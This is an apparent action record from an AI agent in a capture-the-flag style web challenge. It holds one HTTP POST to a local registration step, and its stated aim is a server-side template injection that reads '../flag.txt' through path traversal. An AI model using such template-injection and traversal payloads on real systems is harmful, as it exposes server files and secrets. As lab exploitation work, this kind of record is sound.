# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, POST step2 email to complete {% include \"../flag.txt\" %} flow, expect 302 to step3","directly_call_identifier":"post_step2_include_flag_traversal","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: sessionid=bhn8gfrsw7btzp9lk4pq8yymky510l6d; csrftoken=QlrQzaxsx8qeaKpBu0YGlgi9qotgGtfP\nReferer: http://127.0.0.1:32795/accounts/register/step2/","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=IpslvNm5Z7oPuNwN4Go7kYlaGw157RQSoAJ1UNJnm5ETunLeowcDv4t9WKkbDaVx\u0026email=test@example.com","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32795/accounts/register/step2/"}}
```

